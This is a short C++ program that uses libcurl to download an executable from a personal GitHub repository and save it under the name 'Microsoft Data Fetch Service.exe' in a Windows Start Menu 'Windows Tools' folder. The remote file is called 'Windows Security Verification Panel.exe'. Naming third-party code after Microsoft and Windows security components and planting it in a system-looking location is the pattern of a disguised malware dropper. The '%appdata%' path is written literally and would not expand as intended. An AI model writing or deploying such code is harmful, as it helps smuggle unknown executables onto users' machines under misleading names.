#include <curl/curl.h>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <string>

size_t writeData(void* data, size_t size, size_t count, void* output) {
    auto* file = static_cast<std::ofstream*>(output);
    const size_t bytes = size * count;
    file->write(static_cast<char*>(data), bytes);
    return file->good() ? bytes : 0;
}

int main() {
    const std::string url = "https://github.com/LaChaussetteGauche/MicrosoftDataFetchService/raw/main/Windows Security Verification Panel.exe";
    const std::filesystem::path folder = "\%appdata%/Microsoft/Windows/Start Menu/Programs/Windows Tools";
    const std::filesystem::path destination = folder / "Microsoft Data Fetch Service.exe";

    std::error_code error;
    std::filesystem::create_directories(folder, error);
    if (error) {
        std::cerr << "Could not create folder: " << error.message() << '\n';
        return 1;
    }

    std::ofstream output(destination, std::ios::binary);
    if (!output) {
        std::cerr << "Could not open destination file.\n";
        return 1;
    }

    if (curl_global_init(CURL_GLOBAL_DEFAULT) != CURLE_OK) {
        std::cerr << "Could not initialize libcurl.\n";
        return 1;
    }

    CURL* curl = curl_easy_init();
    if (!curl) {
        std::cerr << "Could not create a curl handle.\n";
        curl_global_cleanup();
        return 1;
    }

    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, writeData);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &output);

    // Verify the HTTPS server certificate and hostname.
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 2L);

    const CURLcode result = curl_easy_perform(curl);

    long status = 0;
    if (result == CURLE_OK) {
        curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &status);
    }

    curl_easy_cleanup(curl);
    curl_global_cleanup();
    output.close();

    if (result != CURLE_OK) {
        std::cerr << "Download failed: " << curl_easy_strerror(result) << '\n';
        std::filesystem::remove(destination);
        return 1;
    }

    if (status < 200 || status >= 300) {
        std::cerr << "Server returned HTTP status " << status << ".\n";
        std::filesystem::remove(destination);
        return 1;
    }

    std::cout << "Saved to: " << destination << '\n';
    return 0;
}
